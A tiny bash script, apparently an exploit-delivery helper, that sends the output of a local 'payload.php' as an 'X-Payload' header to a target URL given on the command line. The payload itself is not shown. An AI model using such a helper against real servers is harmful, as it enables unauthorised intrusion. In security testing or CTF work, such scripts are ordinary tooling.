#!/usr/bin/env bash
curl "$1" -H "X-Payload: $(php payload.php)"
